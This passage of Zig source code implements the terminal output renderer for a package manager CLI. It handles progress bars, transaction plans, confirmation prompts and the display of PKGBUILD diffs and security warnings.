const std = @import("std");
const diagnostics = @import("diagnostics");
const PackageManager = @import("PackageManager");
const config_manager = @import("../config/manager.zig");
const config_model = @import("../config/model.zig");
const output_config = @import("config.zig");
const colors = @import("colors.zig");
const Color = colors.Color;
const fmt = @import("format.zig");
const review_output = @import("review.zig");
const terminal = @import("terminal.zig");
const runtime = @import("../runtime/context.zig");
const parser = @import("../cli/parser.zig");

const SizeDisplay = fmt.SizeDisplay;

const ProgressStyle = enum {
    shell,
    blocks,
    pacman,
    nerdfont,
};

const Settings = struct {
    size_display: SizeDisplay = .megabytes,
    progress_style: ProgressStyle = .shell,
    bar_width: usize = 20,
    collapse_pkgbuild_diff: bool = true,
};

const Bar = struct {
    operation_id: u64,
    name: []const u8,
    action: []const u8,
    current: f64,
    total: f64,
    byte_counts: ?struct { current: u64, total: u64 } = null,
    bytes_per_second: ?u64 = null,
    percentage: u8,
};

const FinalizedBar = struct {
    operation_id: u64,
    name: []const u8,
    action: []const u8,
};

const ProgressLayout = struct {
    label_width: usize,
    gap_width: usize,
    bar_width: usize,
};

const percentage_width: usize = 5;
const baseline_terminal_width: usize = 80;
const minimum_label_width: usize = 12;

/// Runs a backend operation through the common non-UI lifecycle. Package
/// commands only supply their opening message and runner; event rendering,
/// prompts, errors, flushing, and the final transaction result stay identical
/// across ALPM, AUR, Flatpak, AppImage, local, and download commands.
/// The runner must expose
/// `run(context: *runtime.RuntimeContext, operation_context: *PackageManager.OperationContext, invocation: *const parser.Invocation) anyerror!void`.
pub fn output(
    context: *runtime.RuntimeContext,
    opening_message: []const u8,
    no_confirm: bool,
    runner: anytype,
    invocation: *const parser.Invocation,
    success_message: ?[]const u8,
    failure_message: ?[]const u8,
) anyerror!bool {
    var operation_context = PackageManager.OperationContext.init(context.allocator, context.io);
    context.attachTransactionLog(&operation_context);
    defer operation_context.deinit();
    var renderer = try Renderer.init(context, no_confirm);
    defer renderer.deinit();
    try renderer.attach(&operation_context);

    try renderer.begin(opening_message);
    runner.run(context, &operation_context, invocation) catch |err| {
        if (err == error.Cancelled) {
            try renderer.finishCancelled();
            return true;
        }
        if (renderer.reported_failure.load(.acquire)) {
            try renderer.reportTechnicalDetails(err);
            try renderer.finishWithMessage(false, failure_message);
            return false;
        }
        const message = try PackageManager.user_errors.format(context.allocator, err, .{
            .operation = invocation.command.path,
            .subject = if (invocation.positionals.len == 1) invocation.positionals[0] else null,
        });
        defer context.allocator.free(message);
        try renderer.reportError(message);
        try renderer.finishWithMessage(false, failure_message);
        return false;
    };

    try renderer.finishWithMessage(!renderer.failed(), if (renderer.failed()) failure_message else success_message);
    return !renderer.failed();
}

/// Backend-neutral non-UI operation renderer. Any command using the shared
/// OperationContext can attach this renderer and receive the same single-pane
/// transaction output as StandardSinglePaneOutput in the C# CLI.
pub const Renderer = struct {
    context: *runtime.RuntimeContext,
    settings: Settings,
    no_confirm: bool,
    animate: bool,
    operation_context: ?*PackageManager.OperationContext = null,
    subscription: ?u64 = null,
    mutex: std.Io.Mutex = .init,
    owned_data: std.heap.ArenaAllocator,
    bars: std.ArrayList(Bar) = .empty,
    finalized: std.ArrayList(FinalizedBar) = .empty,
    emitted_retrieving: bool = false,
    frame: usize = 0,
    write_failed: std.atomic.Value(bool) = .init(false),
    reported_failure: std.atomic.Value(bool) = .init(false),

    pub fn init(
        context: *runtime.RuntimeContext,
        no_confirm: bool,
    ) !Renderer {
        return .{
            .context = context,
            .settings = try loadSettings(context),
            .no_confirm = no_confirm,
            .animate = context.stdout_is_tty and output_config.supportsAnsi(context),
            .owned_data = std.heap.ArenaAllocator.init(context.allocator),
        };
    }

    pub fn attach(self: *Renderer, operation_context: *PackageManager.OperationContext) !void {
        std.debug.assert(self.operation_context == null);
        self.operation_context = operation_context;
        self.subscription = try operation_context.subscribe(.{
            .function = handleEvent,
            .data = self,
        });
        operation_context.setQuestionHandler(.{
            .function = handleQuestion,
            .data = self,
        });
    }

    pub fn detach(self: *Renderer) void {
        const operation_context = self.operation_context orelse return;
        operation_context.setQuestionHandler(null);
        if (self.subscription) |subscription| {
            _ = operation_context.unsubscribe(subscription);
            self.subscription = null;
        }
        self.operation_context = null;
    }

    pub fn deinit(self: *Renderer) void {
        self.detach();
        self.bars.deinit(self.context.allocator);
        self.finalized.deinit(self.context.allocator);
        self.owned_data.deinit();
    }

    pub fn begin(self: *Renderer, message: []const u8) !void {
        self.mutex.lockUncancelable(self.context.io);
        defer self.mutex.unlock(self.context.io);
        try self.writeColoredLine(.white, ":: {s}", .{message});
        try self.flush();
    }

    pub fn finish(self: *Renderer, success: bool) !void {
        return self.finishWithMessage(success, null);
    }

    pub fn finishWithMessage(
        self: *Renderer,
        success: bool,
        message: ?[]const u8,
    ) !void {
        self.mutex.lockUncancelable(self.context.io);
        defer self.mutex.unlock(self.context.io);
        try self.clearBars();
        self.bars.clearRetainingCapacity();
        if (success) {
            if (message) |value|
                try self.writeColoredLine(.green, ":: {s}", .{value})
            else
                try self.writeColoredLine(.green, ":: Transaction complete.", .{});
        } else {
            if (message) |value|
                try self.writeColoredLine(.red, ":: {s}", .{value})
            else
                try self.writeColoredLine(.red, "Could not complete the requested operation.", .{});
        }
        try self.flush();
    }

    pub fn reportError(self: *Renderer, message: []const u8) !void {
        self.mutex.lockUncancelable(self.context.io);
        defer self.mutex.unlock(self.context.io);
        self.reported_failure.store(true, .release);
        try self.writeColoredLine(.red, "error: {f}", .{PackageManager.user_errors.safe(message)});
        try self.flush();
    }

    pub fn reportTechnicalDetails(self: *Renderer, err: anyerror) !void {
        self.mutex.lockUncancelable(self.context.io);
        defer self.mutex.unlock(self.context.io);
        try self.writeColoredLine(.white, "Operation result: {t}", .{err});
        try self.flush();
    }

    pub fn finishCancelled(self: *Renderer) !void {
        self.mutex.lockUncancelable(self.context.io);
        defer self.mutex.unlock(self.context.io);
        try self.clearBars();
        self.bars.clearRetainingCapacity();
        try self.writeColoredLine(.yellow, "Operation cancelled.", .{});
        try self.flush();
    }

    pub fn failed(self: *const Renderer) bool {
        return self.write_failed.load(.acquire) or self.reported_failure.load(.acquire);
    }

    fn handleEvent(data: ?*anyopaque, event: PackageManager.OperationEvent) void {
        const self: *Renderer = @ptrCast(@alignCast(data.?));
        self.mutex.lockUncancelable(self.context.io);
        defer self.mutex.unlock(self.context.io);
        self.writeEvent(event) catch self.write_failed.store(true, .release);
    }

    fn writeEvent(self: *Renderer, event: PackageManager.OperationEvent) !void {
        switch (event) {
            .progress => |progress| try self.writeProgress(progress),
            .status => |status| try self.writeStatus(status),
            .failure => |failure| {
                const message = try PackageManager.user_errors.formatEvent(self.context.allocator, failure);
                defer self.context.allocator.free(message);
                if (failure.recoverable) {
                    try self.writeColoredLine(.yellow, "warning: {s}", .{message});
                } else {
                    try self.writeColoredLine(.red, "error: {s}", .{message});
                    self.reported_failure.store(true, .release);
                }
            },
            .completed => |completed| try self.completeOperation(completed.envelope.operation_id),
            .started => {},
        }
        try self.flush();
    }

    fn writeStatus(self: *Renderer, status: anytype) !void {
        const code = status.code orelse "";
        if (std.mem.eql(u8, code, "alpm.scriptlet")) {
            const line = std.mem.trimEnd(u8, status.message, " \t\r\n");
            if (line.len == 0) {
                try self.writeColoredLine(.magenta, "Running scriptlet...", .{});
            } else {
                try self.writeColoredLine(.magenta, "Scriptlet: {s}", .{line});
            }
        } else if (std.mem.eql(u8, code, "alpm.pacnew")) {
            try self.writeColoredLine(.yellow, ":: pacnew stored @ {s}{s}", .{
                status.message,
                if (std.mem.endsWith(u8, status.message, ".pacnew")) "" else ".pacnew",
            });
        } else if (std.mem.eql(u8, code, "alpm.pacsave")) {
            try self.writeColoredLine(.yellow, ":: pacsave stored @ {s}{s}", .{
                status.message,
                if (std.mem.endsWith(u8, status.message, ".pacsave")) "" else ".pacsave",
            });
        } else if (std.mem.eql(u8, code, "alpm.replaces")) {
            try self.writeColoredLine(.white, ":: {s}", .{status.message});
        } else if (std.mem.startsWith(u8, code, "download.")) {
            // Progress events already communicate the download lifecycle. The
            // separate started/completed status messages are redundant.
            return;
        } else if (std.mem.startsWith(u8, code, "alpm.")) {
            // StandardSinglePaneOutput intentionally does not echo libalpm's
            // general informational event stream.
            return;
        } else if (status.message.len > 0) {
            const color: Color = switch (status.level) {
                .debug => .gray,
                .information => .white,
                .warning => .yellow,
                .success => .green,
            };
            try self.writeColoredLine(color, "{s}", .{status.message});
        }
    }

    fn writeProgress(self: *Renderer, progress: anytype) !void {
        const update = progress.update;
        if (update.stage) |stage| {
            // AUR RPC and cgit responses are metadata requests, not package
            // downloads. They are commonly chunked without a Content-Length,
            // so exposing them as download bars produces a misleading 0/0
            // PackageDownload entry.
            if (std.mem.eql(u8, stage, "aur-http")) return;
            if (std.mem.eql(u8, stage, "hook")) {
                const line = update.message orelse "";
                if (line.len == 0) {
                    try self.writeColoredLine(.magenta, "Running hook...", .{});
                } else {
                    try self.writeColoredLine(.magenta, "Hook: {s}", .{line});
                }
                return;
            }
            // The downloader publishes a richer child event for sync downloads;
            // suppress the duplicate legacy ALPM transaction progress event.
            if (progress.envelope.kind == .sync and
                progress.envelope.backend == .alpm and
                std.mem.eql(u8, stage, "transaction")) return;
        }

        const action = progressAction(progress);
        const is_download = progress.envelope.backend == .download or
            (update.stage != null and startsWithIgnoreCase(update.stage.?, "download"));
        if (is_download and !self.emitted_retrieving) {
            self.emitted_retrieving = true;
            try self.writeColoredLine(.white, ":: Retrieving packages...", .{});
        }

        const subject = update.message orelse progress.envelope.subject orelse "unknown";
        const name = try self.progressDisplayName(progress.envelope.backend, subject);
        const percentage_count: u64 = if (update.percentage) |percentage|
            @intFromFloat(std.math.clamp(percentage, 0, 100))
        else
            0;
        const raw_current = update.bytes_completed orelse update.completed orelse percentage_count;
        const raw_total = update.bytes_total orelse update.total orelse if (update.percentage != null) @as(u64, 100) else 0;
        const has_byte_counts = update.bytes_completed != null or update.bytes_total != null;
        const current = if (has_byte_counts) convertSize(self.settings.size_display, raw_current) else @as(f64, @floatFromInt(raw_current));
        const total = if (has_byte_counts) convertSize(self.settings.size_display, raw_total) else @as(f64, @floatFromInt(raw_total));
        const percentage = progressPercentage(update, raw_current, raw_total);
        try self.updateBar(.{
            .operation_id = progress.envelope.operation_id,
            .name = name,
            .action = action,
            .current = current,
            .total = total,
            .byte_counts = if (has_byte_counts) .{ .current = raw_current, .total = raw_total } else null,
            .bytes_per_second = update.bytes_per_second,
            .percentage = percentage,
        });
    }

    fn updateBar(self: *Renderer, bar: Bar) !void {
        if (!self.animate) {
            if (bar.percentage < 100 or self.wasFinalized(bar.operation_id, bar.name, bar.action)) return;
            try self.appendFinalized(bar.operation_id, bar.name, bar.action);
            try self.writeBarLine(bar);
            return;
        }

        try self.clearBars();
        var found: ?usize = null;
        for (self.bars.items, 0..) |candidate, index| {
            if (candidate.operation_id == bar.operation_id and
                std.mem.eql(u8, candidate.name, bar.name))
            {
                found = index;
                break;
            }
        }
        if (bar.percentage >= 100) {
            if (!self.wasFinalized(bar.operation_id, bar.name, bar.action)) {
                try self.writeBarLine(bar);
                try self.appendFinalized(bar.operation_id, bar.name, bar.action);
            }
            if (found) |index| _ = self.bars.orderedRemove(index);
        } else if (found) |index| {
            self.bars.items[index].current = bar.current;
            self.bars.items[index].total = bar.total;
            self.bars.items[index].byte_counts = bar.byte_counts;
            self.bars.items[index].bytes_per_second = bar.bytes_per_second;
            self.bars.items[index].percentage = bar.percentage;
            if (!std.mem.eql(u8, self.bars.items[index].action, bar.action)) {
                self.bars.items[index].action = try self.owned_data.allocator().dupe(u8, bar.action);
            }
        } else {
            try self.bars.append(self.context.allocator, try self.ownedBar(bar));
        }
        self.frame +%= 1;
        try self.drawBars();
    }

    fn ownedBar(self: *Renderer, bar: Bar) !Bar {
        const allocator = self.owned_data.allocator();
        return .{
            .operation_id = bar.operation_id,
            .name = try allocator.dupe(u8, bar.name),
            .action = try allocator.dupe(u8, bar.action),
            .current = bar.current,
            .total = bar.total,
            .byte_counts = bar.byte_counts,
            .bytes_per_second = bar.bytes_per_second,
            .percentage = bar.percentage,
        };
    }

    fn progressDisplayName(
        self: *Renderer,
        backend: PackageManager.OperationBackend,
        subject: []const u8,
    ) ![]const u8 {
        if (backend != .flatpak) return std.fs.path.basename(subject);
        return formatFlatpakRef(self.owned_data.allocator(), subject);
    }

    fn appendFinalized(self: *Renderer, operation_id: u64, name: []const u8, action: []const u8) !void {
        const allocator = self.owned_data.allocator();
        try self.finalized.append(self.context.allocator, .{
            .operation_id = operation_id,
            .name = try allocator.dupe(u8, name),
            .action = try allocator.dupe(u8, action),
        });
    }

    fn wasFinalized(self: *const Renderer, operation_id: u64, name: []const u8, action: []const u8) bool {
        for (self.finalized.items) |item| {
            if (item.operation_id == operation_id and
                std.mem.eql(u8, item.name, name) and
                std.mem.eql(u8, item.action, action)) return true;
        }
        return false;
    }

    fn completeOperation(self: *Renderer, operation_id: u64) !void {
        if (!self.animate) return;
        var has_bars = false;
        for (self.bars.items) |bar| {
            if (bar.operation_id == operation_id) {
                has_bars = true;
                break;
            }
        }
        if (!has_bars) return;

        try self.clearBars();
        var index: usize = 0;
        while (index < self.bars.items.len) {
            if (self.bars.items[index].operation_id == operation_id) {
                _ = self.bars.orderedRemove(index);
            } else {
                index += 1;
            }
        }
        try self.drawBars();
    }

    fn clearBars(self: *Renderer) !void {
        if (!self.animate) return;
        for (self.bars.items) |_| try self.context.stdout.writeAll("\x1b[1A\x1b[2K");
        if (self.bars.items.len > 0) try self.context.stdout.writeByte('\r');
    }

    fn drawBars(self: *Renderer) !void {
        if (!self.animate) return;
        for (self.bars.items) |bar| try self.writeBarLine(bar);
    }

    fn writeBarLine(self: *Renderer, bar: Bar) !void {
        const width = terminalWidth(self.context);
        const layout = progressLayout(width, self.settings.bar_width);

        var left_buffer = std.Io.Writer.Allocating.init(self.context.allocator);
        defer left_buffer.deinit();
        if (self.settings.size_display == .auto and bar.byte_counts != null) {
            const counts = bar.byte_counts.?;
            var current_buffer: [64]u8 = undefined;
            var total_buffer: [64]u8 = undefined;
            const current = try fmt.formatSizeInto(&current_buffer, .auto, counts.current);
            const total = try fmt.formatSizeInto(&total_buffer, .auto, counts.total);
            try left_buffer.writer.print("({s}/{s}) {s} {s}", .{ current, total, bar.action, bar.name });
        } else {
            try left_buffer.writer.print("({d:.0}/{d:.0}) {s} {s}", .{ bar.current, bar.total, bar.action, bar.name });
        }
        const label = left_buffer.writer.buffered();
        const left = terminalPrefix(label, layout.label_width);
        var speed_buffer: [64]u8 = undefined;
        const speed: ?[]const u8 = if (bar.bytes_per_second) |rate| blk: {
            const text = try formatSpeedInto(&speed_buffer, rate);
            const fits = left.bytes.len == label.len and layout.label_width - left.columns > text.len;
            break :blk if (fits) text else null;
        } else null;

        try self.context.stdout.writeAll(left.bytes);
        if (speed) |text| {
            try self.context.stdout.splatByteAll(' ', layout.label_width - left.columns - text.len);
            try self.context.stdout.writeAll(text);
        } else {
            try self.context.stdout.splatByteAll(' ', layout.label_width - left.columns);
        }
        try self.context.stdout.splatByteAll(' ', layout.gap_width);
        try renderBar(
            self.context.stdout,
            bar.percentage,
            self.frame,
            self.settings.progress_style,
            layout.bar_width,
            !self.animate,
        );
        try self.context.stdout.print(" {d: >3}%\n", .{bar.percentage});
    }

    fn writeColoredLine(self: *Renderer, color: Color, comptime format: []const u8, args: anytype) !void {
        if (self.animate) try self.clearBars();
        if (output_config.supportsAnsi(self.context)) try self.context.stdout.writeAll(colors.colorCode(color));
        try self.context.stdout.print(format, args);
        if (output_config.supportsAnsi(self.context)) try self.context.stdout.writeAll(colors.reset);
        try self.context.stdout.writeByte('\n');
        if (self.animate) try self.drawBars();
    }

    fn flush(self: *Renderer) !void {
        try self.context.stdout.flush();
        try self.context.stderr.flush();
    }

    fn handleQuestion(data: ?*anyopaque, question: PackageManager.OperationQuestion) PackageManager.OperationQuestionResponse {
        const self: *Renderer = @ptrCast(@alignCast(data.?));
        self.mutex.lockUncancelable(self.context.io);
        defer self.mutex.unlock(self.context.io);
        if (question.kind == .select_optional_dependencies and
            allOptionalDependenciesInstalled(question))
        {
            return .{ .choices = &.{} };
        }
        if (self.no_confirm) {
            if (question.kind == .confirm_transaction) {
                self.clearBars() catch self.write_failed.store(true, .release);
                self.renderTransactionPlan(question) catch {
                    self.write_failed.store(true, .release);
                    if (isRemovalQuestion(question)) return .declined;
                };
                self.drawBars() catch self.write_failed.store(true, .release);
                return .accepted;
            }
            if (question.kind == .review_changes) {
                if (hasSecurityFindings(question)) {
                    return self.askQuestion(question) catch {
                        self.write_failed.store(true, .release);
                        return defaultResponse(question);
                    };
                }
                self.clearBars() catch self.write_failed.store(true, .release);
                self.renderReview(question, false) catch self.write_failed.store(true, .release);
                self.drawBars() catch self.write_failed.store(true, .release);
                return safeReviewDefault(question);
            }
            return automaticResponse(question.kind);
        }
        return self.askQuestion(question) catch {
            self.write_failed.store(true, .release);
            if (isRemovalQuestion(question)) return .declined;
            return defaultResponse(question);
        };
    }

    fn askQuestion(self: *Renderer, question: PackageManager.OperationQuestion) !PackageManager.OperationQuestionResponse {
        try self.clearBars();
        defer self.drawBars() catch self.write_failed.store(true, .release);
        return switch (question.kind) {
            .confirmation => if (try self.confirm(question.prompt, true)) .accepted else .declined,
            .import_pgp_key => if (try self.confirm(question.prompt, false)) .accepted else .declined,
            .confirm_transaction => blk: {
                try self.renderTransactionPlan(question);
                const default_approved = defaultResponse(question) == .accepted;
                if (isRemovalQuestion(question)) {
                    break :blk if (try self.confirmInput(question.prompt, default_approved, true)) .accepted else .declined;
                }
                break :blk if (try self.confirm(question.prompt, default_approved)) .accepted else .declined;
            },
            .review_changes => blk: {
                try self.renderReview(question, true);
                const default_approved = safeReviewDefault(question) == .accepted;
                break :blk if (try self.confirm(question.prompt, default_approved)) .accepted else .declined;
            },
            .select_one, .select_provider => .{ .choice = try self.selectOne(question) },
            .select_many, .select_optional_dependencies => .{ .choices = try self.selectMany(question) },
        };
    }

    fn renderTransactionPlan(
        self: *Renderer,
        question: PackageManager.OperationQuestion,
    ) !void {
        const plan = question.transaction_plan orelse return error.MissingTransactionPlan;
        try self.writeColoredLine(.cyan, "Packages to {s}:", .{@tagName(plan.action)});
        for (plan.packages) |package| {
            var download_buffer: [64]u8 = undefined;
            var installed_buffer: [64]u8 = undefined;
            const download = transactionSizeText(
                &download_buffer,
                self.settings.size_display,
                package.download_size,
                package.source,
            );
            const installed = if (plan.action == .remove and package.installed_size == null) "Unknown" else transactionSizeText(
                &installed_buffer,
                self.settings.size_display,
                package.installed_size,
                package.source,
            );
            try self.writeColoredLine(.white, "  {f} {f} [{s}, {s}]", .{
                diagnostics.visibleLine(package.name),
                diagnostics.visibleLine(package.version orelse (if (plan.action == .remove) "unknown version" else "version determined during build")),
                transactionRoleName(package.role),
                transactionSourceName(package.source),
            });
            if (plan.action == .remove) {
                try self.writeColoredLine(.gray, "    removed size: {s}", .{installed});
            } else {
                try self.writeColoredLine(.gray, "    download: {s}; installed: {s}", .{
                    download,
                    installed,
                });
            }
        }
        for (plan.migrations) |migration| {
            try self.writeColoredLine(.cyan, "  Preserve {f}: {f} -> {f} ({f})", .{
                diagnostics.visibleLine(migration.path),        diagnostics.visibleLine(migration.source orelse "unowned"),
                diagnostics.visibleLine(migration.destination), diagnostics.visibleLine(migration.origin),
            });
        }
        if (plan.total_download_size) |size| {
            var buffer: [64]u8 = undefined;
            try self.writeColoredLine(.cyan, "Total download: {s}", .{
                transactionSizeText(&buffer, self.settings.size_display, size, .repository),
            });
        }
        if (plan.total_installed_size) |size| {
            var buffer: [64]u8 = undefined;
            try self.writeColoredLine(.cyan, "{s}: {s}", .{
                if (plan.action == .remove) "Total removed size" else "Total installed",
                transactionSizeText(&buffer, self.settings.size_display, size, .repository),
            });
        }
        if (plan.net_installed_size) |size| {
            var buffer: [64]u8 = undefined;
            const absolute: u64 = @abs(size);
            const value = transactionSizeText(&buffer, self.settings.size_display, absolute, .repository);
            try self.writeColoredLine(.cyan, "Net installed-size change: {s}{s}", .{
                if (size < 0) "-" else "+",
                value,
            });
        }
        try self.context.stdout.flush();
    }

    fn renderReview(
        self: *Renderer,
        question: PackageManager.OperationQuestion,
        include_diff: bool,
    ) !void {
        const review = question.review orelse return error.MissingReviewPayload;
        if (include_diff) {
            const lines = try review_output.buildDiff(
                self.context.allocator,
                review.old_content,
                review.new_content,
            );
            defer self.context.allocator.free(lines);
            if (self.settings.collapse_pkgbuild_diff and review.old_content.len > 0) {
                const sections = try review_output.collapsedSections(self.context.allocator, lines);
                defer self.context.allocator.free(sections);
                if (sections.len == 0) {
                    try self.writeColoredLine(.gray, "No PKGBUILD changes.", .{});
                } else {
                    var previous_end: usize = 0;
                    for (sections) |section| {
                        try self.renderOmittedLines(section.start - previous_end);
                        try self.renderDiffLines(lines[section.start..section.end]);
                        previous_end = section.end;
                    }
                    try self.renderOmittedLines(lines.len - previous_end);
                }
            } else {
                try self.renderDiffLines(lines);
            }
        }

        if (review.findings.len > 0) {
            try self.writeColoredLine(
                .red,
                "PKGBUILD security warnings — these commands fetch/execute code outside Shelly's control:",
                .{},
            );
            for (review.findings) |finding| {
                const color: Color = if (finding.severity == .critical) .red else .yellow;
                try self.writeColoredLine(color, "  • {f} used in {f}", .{
                    diagnostics.visible(finding.tool),
                    diagnostics.visible(finding.hook),
                });
                if (finding.message.len != 0)
                    try self.writeColoredLine(color, "    {f}", .{diagnostics.visible(finding.message)});
                try self.writeColoredLine(.gray, "    {f}", .{diagnostics.visible(finding.matched_line)});
            }
        }

        for (review.related_files) |file| {
            try self.writeColoredLine(.cyan, "Source file: {f}", .{diagnostics.visible(file.name)});
            try self.writeColoredLine(.yellow, "{f}", .{diagnostics.visible(file.content)});
        }
    }

    fn renderDiffLines(self: *Renderer, lines: []const review_output.DiffLine) !void {
        for (lines) |line| switch (line.kind) {
            .unchanged => try self.writeColoredLine(.white, "{f}", .{diagnostics.visible(line.text)}),
            .added => try self.writeColoredLine(.green, "+ {f}", .{diagnostics.visible(line.text)}),
            .removed => try self.writeColoredLine(.red, "- {f}", .{diagnostics.visible(line.text)}),
        };
    }

    fn renderOmittedLines(self: *Renderer, count: usize) !void {
        if (count > 0)
            try self.writeColoredLine(.gray, "… {d} unchanged lines omitted …", .{count});
    }

    fn confirm(self: *Renderer, prompt: []const u8, default_value: bool) !bool {
        return self.confirmInput(prompt, default_value, false);
    }

    fn confirmInput(self: *Renderer, prompt: []const u8, default_value: bool, require_newline: bool) !bool {
        const reader = self.context.stdin orelse return if (require_newline) false else default_value;
        while (true) {
            try self.context.stdout.print("{f} ({s}) ", .{ diagnostics.visible(prompt), if (default_value) "Y/n" else "y/N" });
            try self.context.stdout.flush();
            // Removal requires a submitted answer. EOF, including an unfinished
            // line of whitespace, must not be mistaken for pressing Enter.
            const input = if (require_newline)
                reader.takeDelimiterInclusive('\n') catch |err| switch (err) {
                    error.EndOfStream => return false,
                    else => return err,
                }
            else
                (try reader.takeDelimiter('\n')) orelse return default_value;
            const answer = std.mem.trim(u8, input, " \t\r\n");
            if (answer.len == 0) return default_value;
            if (std.ascii.eqlIgnoreCase(answer, "y") or std.ascii.eqlIgnoreCase(answer, "yes")) return true;
            if (std.ascii.eqlIgnoreCase(answer, "n") or std.ascii.eqlIgnoreCase(answer, "no")) return false;
            try self.context.stdout.writeAll("Please answer 'y' or 'n'.\n");
        }
    }

    fn selectOne(self: *Renderer, question: PackageManager.OperationQuestion) !usize {
        if (question.options.len == 0 or self.context.stdin == null) return 0;
        try self.context.stdout.print("{f}\n", .{diagnostics.visible(question.prompt)});
        for (question.options, 0..) |option, index| {
            try self.context.stdout.print("  {d}) {f}\n", .{ index + 1, diagnostics.visibleLine(option.label) });
        }
        while (true) {
            try self.context.stdout.print("Select [1-{d}] (1): ", .{question.options.len});
            try self.context.stdout.flush();
            const input = (try self.context.stdin.?.takeDelimiter('\n')) orelse return 0;
            const answer = std.mem.trim(u8, input, " \t\r\n");
            if (answer.len == 0) return 0;
            const selected = std.fmt.parseInt(usize, answer, 10) catch continue;
            if (selected >= 1 and selected <= question.options.len) return selected - 1;
        }
    }

    fn selectMany(self: *Renderer, question: PackageManager.OperationQuestion) ![]const usize {
        if (question.options.len == 0 or self.context.stdin == null) return &.{};
        try self.context.stdout.print("{f}\n", .{diagnostics.visible(question.prompt)});
        for (question.options, 0..) |option, index| {
            const installed = if (option.is_installed) "Installed" else "Not Installed";
            try self.context.stdout.print("  {d}) {f} : {f} : {s}\n", .{ index + 1, diagnostics.visibleLine(option.label), diagnostics.visibleLine(option.description), installed });
        }
        try self.context.stdout.writeAll("Select numbers separated by commas (none): ");
        try self.context.stdout.flush();
        const input = (try self.context.stdin.?.takeDelimiter('\n')) orelse return &.{};
        const answer = std.mem.trim(u8, input, " \t\r\n");
        if (answer.len == 0) return &.{};
        var selected: std.ArrayList(usize) = .empty;
        const allocator = self.owned_data.allocator();
        var pieces = std.mem.splitScalar(u8, answer, ',');
        while (pieces.next()) |piece| {
            const number = std.fmt.parseInt(usize, std.mem.trim(u8, piece, " \t"), 10) catch continue;
            if (number >= 1 and number <= question.options.len) try selected.append(allocator, number - 1);
        }
        return selected.toOwnedSlice(allocator);
    }
};

fn loadSettings(context: *runtime.RuntimeContext) !Settings {
    const manager = config_manager.Manager.init(context);
    const config = manager.read() catch try config_model.Config.defaults(context.allocator);
    return .{
        .size_display = fmt.parseSizeDisplay(stringValue(&config, "FileSizeDisplay") orelse "Megabytes"),
        .progress_style = parseProgressStyle(stringValue(&config, "ProgressBarStyle") orelse "Shell"),
        .bar_width = integerValue(&config, "ProgressBarWidth") orelse 20,
        .collapse_pkgbuild_diff = boolValue(&config, "CollapsePkgbuildDiff") orelse true,
    };
}

fn boolValue(config: *const config_model.Config, key: []const u8) ?bool {
    const value = config.values.get(key) orelse return null;
    return if (value == .bool) value.bool else null;
}

fn stringValue(config: *const config_model.Config, key: []const u8) ?[]const u8 {
    const value = config.values.get(key) orelse return null;
    return if (value == .string) value.string else null;
}

fn integerValue(config: *const config_model.Config, key: []const u8) ?usize {
    const value = config.values.get(key) orelse return null;
    return switch (value) {
        .integer => |integer| if (integer > 0) @intCast(integer) else null,
        else => null,
    };
}

fn parseProgressStyle(value: []const u8) ProgressStyle {
    if (std.ascii.eqlIgnoreCase(value, "Blocks")) return .blocks;
    if (std.ascii.eqlIgnoreCase(value, "Pacman")) return .pacman;
    if (std.ascii.eqlIgnoreCase(value, "Nerdfont")) return .nerdfont;
    return .shell;
}

fn convertSize(display: SizeDisplay, bytes: u64) f64 {
    const divisor: f64 = switch (display) {
        .bytes, .auto => 1,
        .megabytes => 1024 * 1024,
        .gigabytes => 1024 * 1024 * 1024,
    };
    return @as(f64, @floatFromInt(bytes)) / divisor;
}

fn formatSpeedInto(buffer: []u8, bytes_per_second: u64) ![]const u8 {
    var size_buffer: [32]u8 = undefined;
    const size = try fmt.formatSizeInto(&size_buffer, .auto, bytes_per_second);
    return std.fmt.bufPrint(buffer, "{s}/s", .{size});
}

fn transactionSizeText(
    buffer: []u8,
    display: SizeDisplay,
    size: ?u64,
    source: PackageManager.OperationTransactionPackageSource,
) []const u8 {
    const value = size orelse return if (source == .repository)
        "Resolved by standard transaction"
    else
        "Determined during build";
    return fmt.formatSizeInto(buffer, display, value) catch "?";
}

fn transactionRoleName(role: PackageManager.OperationTransactionPackageRole) []const u8 {
    return switch (role) {
        .requested => "requested",
        .dependency => "dependency",
        .runtime_dependency => "runtime dependency",
        .build_dependency => "build dependency",
        .check_dependency => "check dependency",
        .optional_dependency => "optional dependency",
    };
}

fn transactionSourceName(source: PackageManager.OperationTransactionPackageSource) []const u8 {
    return switch (source) {
        .repository => "repository",
        .aur => "AUR",
        .local => "local",
    };
}

fn progressPercentage(update: anytype, current: u64, total: u64) u8 {
    if (update.percentage) |percentage| {
        if (percentage <= 0) return 0;
        if (percentage >= 100) return 100;
        return @intFromFloat(percentage);
    }
    if (total == 0) return 0;
    return @intCast(@min(@as(u64, 100), current * 100 / total));
}

fn progressAction(progress: anytype) []const u8 {
    if (progress.envelope.backend == .download) {
        const subject = progress.envelope.subject orelse "";
        return if (std.mem.endsWith(u8, subject, ".db") or std.mem.endsWith(u8, subject, ".db.sig"))
            "DatabaseDownload"
        else
            "PackageDownload";
    }
    if (progress.update.native_code) |native_code| {
        if (progress.envelope.backend == .alpm) return switch (native_code) {
            0 => "AddStart",
            1 => "UpgradeStart",
            2 => "DowngradeStart",
            3 => "ReinstallStart",
            4 => "RemoveStart",
            5 => "ConflictsStart",
            6 => "DiskspaceStart",
            7 => "IntegrityStart",
            8 => "LoadStart",
            9 => "KeyringStart",
            100 => "PackageDownload",
            101 => "DatabaseDownload",
            else => operationAction(progress.envelope.kind),
        };
        if (progress.envelope.backend == .aur) return switch (native_code) {
            200 => "MakepkgBuild",
            201 => "MakepkgPackage",
            202 => "AurDownload",
            else => operationAction(progress.envelope.kind),
        };
    }
    if (progress.update.stage) |stage| {
        if (!std.mem.eql(u8, stage, "transaction")) return stage;
    }
    return operationAction(progress.envelope.kind);
}

fn formatFlatpakRef(
    allocator: std.mem.Allocator,
    reference: []const u8,
) ![]const u8 {
    var parts = std.mem.splitScalar(u8, reference, '/');
    const kind = parts.next() orelse return reference;
    const id = parts.next() orelse return reference;
    const architecture = parts.next() orelse return reference;
    const branch = parts.next() orelse return reference;
    if (kind.len == 0 or id.len == 0 or architecture.len == 0 or
        branch.len == 0 or parts.next() != null)
        return reference;
    return std.fmt.allocPrint(
        allocator,
        "{s} ({s}, {s}, {s})",
        .{ id, branch, architecture, kind },
    );
}

fn operationAction(kind: PackageManager.OperationKind) []const u8 {
    return switch (kind) {
        .install => "Install",
        .remove => "Remove",
        .update => "Update",
